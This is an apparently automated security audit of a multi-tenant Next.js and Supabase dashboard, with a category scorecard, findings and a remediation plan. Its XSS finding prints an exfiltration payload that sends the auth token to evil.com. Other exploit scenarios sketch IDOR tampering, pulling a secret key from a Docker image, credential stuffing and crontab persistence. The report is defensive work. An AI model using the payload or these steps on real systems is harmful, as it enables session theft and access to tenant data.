# Security vibe audit

Overall security posture: F (Accident waiting to happen, score 9/10)

## Executive summary
This appears to be a multi-tenant SaaS dashboard built with Next.js 15, Supabase, Prisma, Vercel. Security posture looks startup-grade. Auth model: JWT stored in localStorage. Biggest problems: Cross-tenant data access via unscoped record fetches, JWT stored in localStorage (XSS = full account takeover), No rate limiting on any endpoint.

## 10-category scorecard
| Category | Score | Meaning | Evidence | Priority |
| --- | --- | --- | --- | --- |
| Authentication | 8 | JWT stored in localStorage makes any XSS a full account takeover. No rate limiting on login. | src/lib/auth.ts: localStorage.setItem('auth_token', token); src/app/api/auth/login/route.ts: No rate-limit middleware on login endpoint | Fix soon |
| Authorization and tenant isolation | 9 | Record fetches by ID without org/user ownership guard. Cross-tenant access is trivial. | src/app/api/projects/[id]/route.ts: prisma.project.findUnique({ where: { id } }) with no orgId filter; src/app/api/targets/[id]/route.ts: Same pattern — record lookup by id without ownership guard | Fix now |
| Input handling and injection risk | 5 | Prisma ORM prevents raw SQL injection, but no request validation (Zod/Joi) on API inputs. | src/app/api/projects/[id]/route.ts: No input schema validation on request body or params | Prioritize |
| Cross-site scripting and frontend trust | 8 | dangerouslySetInnerHTML renders user-controlled content without sanitization. | src/components/Profile.tsx: dangerouslySetInnerHTML={{ __html: html }} with unsanitized input | Fix soon |
| API and backend exposure | 6 | Multiple API routes lack auth middleware. No rate limiting anywhere. | GET /api/projects/:id: No auth hint detected in route handler; GET /api/targets/:id: No auth hint detected in route handler | Prioritize |
| Secrets and configuration hygiene | 9 | Supabase service-role key in .env file copied into Docker image. Key pattern present in repo. | .env: SUPABASE_SERVICE_ROLE_KEY with sk_test_ prefix; Dockerfile: COPY .env /app/.env bakes secrets into container image | Fix now |
| Dependency and supply chain risk | 3 | No critical CVEs found. jsonwebtoken is a sensitive dependency but current version is maintained. | package.json: jsonwebtoken@9 — sensitive package, verify it stays updated | Schedule cleanup |
| Data protection and privacy exposure | 4 | No evidence of PII logging controls or data export safeguards. Unclear retention policy. | No structured audit logging or PII redaction found in codebase | Schedule cleanup |
| Infrastructure and deployment posture | 6 | Docker runs as root. No CSP, HSTS, or X-Frame-Options headers configured. .env copied into image. | Dockerfile: USER root — container runs with full privileges; No Content-Security-Policy, Strict-Transport-Security, or X-Frame-Options headers found | Prioritize |
| Monitoring, abuse resistance, and recovery | 6 | No audit logging, no alerting, no rate limiting, no failed-login monitoring. You would not know you were attacked. | No Sentry, Datadog, PagerDuty, or audit_log references found; No rate-limit or throttle middleware detected | Prioritize |

## Top 5 risks
1. Cross-tenant data access through ID tampering — Any authenticated user can read or modify another tenant's projects and targets by changing the record ID in the URL
1. Full account takeover via XSS — JWT in localStorage + dangerouslySetInnerHTML = any XSS steals the auth token and hijacks the session
1. Service-role key baked into Docker image — Anyone with access to the container image gets full Supabase admin access — bypasses all row-level security
1. Zero abuse detection or alerting — An attacker could exfiltrate all tenant data without triggering any alert
1. No rate limiting on authentication or API endpoints — Credential stuffing and enumeration attacks are trivially cheap

## Findings
### Unscoped tenant record fetch (IDOR)
Severity: Critical
Category: Authorization and tenant isolation
Confidence: 0.93
Affected files: src/app/api/projects/[id]/route.ts, src/app/api/targets/[id]/route.ts
Affected routes: GET /api/projects/:id, GET /api/targets/:id
Why it matters: A direct object reference allows any authenticated user to access records belonging to other tenants
Exploit scenario: Log in as user A. Change the project ID in the URL to a project belonging to user B. The API returns user B's data without checking ownership.
Fix: Add an orgId or userId filter to every Prisma query that fetches by record ID. Create a centralized authz helper like `scopedFindUnique(model, id, orgId)` and use it everywhere.

### JWT stored in localStorage
Severity: High
Category: Authentication
Confidence: 0.95
Affected files: src/lib/auth.ts
Why it matters: localStorage is accessible to any JavaScript running on the page. A single XSS vulnerability = full account takeover.
Exploit scenario: Inject a script via the Profile component's dangerouslySetInnerHTML. The script reads localStorage.getItem('auth_token') and sends it to an attacker-controlled endpoint.
Fix: Move the JWT to an httpOnly, Secure, SameSite=Strict cookie. Remove all localStorage token reads.

### Unsanitized HTML rendering (XSS)
Severity: High
Category: Cross-site scripting and frontend trust
Confidence: 0.95
Affected files: src/components/Profile.tsx
Why it matters: User-controlled content rendered via dangerouslySetInnerHTML executes arbitrary JavaScript
Exploit scenario: A user sets their profile bio to `<img src=x onerror=fetch('https://evil.com?t='+localStorage.auth_token)>`. Any visitor to that profile leaks their auth token.
Fix: Use DOMPurify to sanitize HTML before rendering, or switch to a safe markdown renderer.

### Service-role key in repo and Docker image
Severity: Critical
Category: Secrets and configuration hygiene
Confidence: 0.92
Affected files: .env, Dockerfile
Why it matters: The Supabase service-role key bypasses row-level security. Leaking it gives full database admin access.
Exploit scenario: Pull the Docker image from the registry. Run `cat /app/.env` to extract the service-role key. Use it to query Supabase directly and read all tenant data.
Fix: Remove .env from the Docker COPY. Use runtime environment variables or a secrets manager. Add .env to .dockerignore. Rotate the exposed key.

### No rate limiting on any endpoint
Severity: High
Category: API and backend exposure
Confidence: 0.88
Affected routes: POST /api/auth/login, GET /api/projects/:id, GET /api/targets/:id
Why it matters: Without rate limiting, credential stuffing, brute-force, and enumeration attacks are cheap and fast
Exploit scenario: Script 10,000 login attempts per minute against /api/auth/login with a credential dump. No throttling, no lockout, no alert.
Fix: Add rate-limit middleware (e.g., express-rate-limit or Vercel edge middleware) to auth and sensitive API routes.

### Docker container runs as root
Severity: Medium
Category: Infrastructure and deployment posture
Confidence: 0.9
Affected files: Dockerfile
Why it matters: If an attacker gains code execution inside the container, root access makes lateral movement and persistence easier
Exploit scenario: Exploit a code execution vulnerability in the app. Because the container runs as root, write to /etc/crontab for persistence or access host-mounted volumes.
Fix: Add `USER node` (or a dedicated non-root user) to the Dockerfile after installing dependencies.

## Remediation plan
### Fix today
- Scope all record fetches by orgId/userId — patch projects and targets routes immediately
- Move JWT from localStorage to httpOnly cookie
- Remove .env from Dockerfile COPY, add .env to .dockerignore, rotate the Supabase service-role key
### Fix this week
- Sanitize all dangerouslySetInnerHTML usage with DOMPurify
- Add rate-limit middleware to login and sensitive API routes
- Create a centralized authz helper and add regression tests for tenant isolation
- Switch Docker container to non-root user
### Fix this month
- Add structured audit logging for auth events and data access
- Set up alerting (Sentry or similar) for error spikes and failed login bursts
- Add CSP, HSTS, and X-Frame-Options headers
- Add input validation (Zod) to all API route handlers
- Review and document data retention and PII handling

## How bad is this really?
This app looks like it has auth because there is a login screen and JWT tokens. But behind the login screen, any user can read any other user's data by changing an ID in the URL, and a single XSS bug hands over the entire session. The Supabase service-role key is baked into the Docker image. There is zero monitoring — you would not know you were breached. This is demo-safe but absolutely not safe for paying customers.

## Founder lie detector
Looks secure: Login screen exists, JWT tokens are issued, Prisma prevents raw SQL injection.
Actually secure: Tenant isolation is missing in API routes, XSS leads to full takeover, secrets are in the container image, and there is no monitoring.
Secure enough for demos: yes
Secure enough for paid users: no

## Public embarrassment risk
- Customer A reads Customer B's project data via trivial ID tampering
- Auth tokens stolen via profile XSS and posted to a paste site
- Service-role key extracted from public Docker image, full database dumped
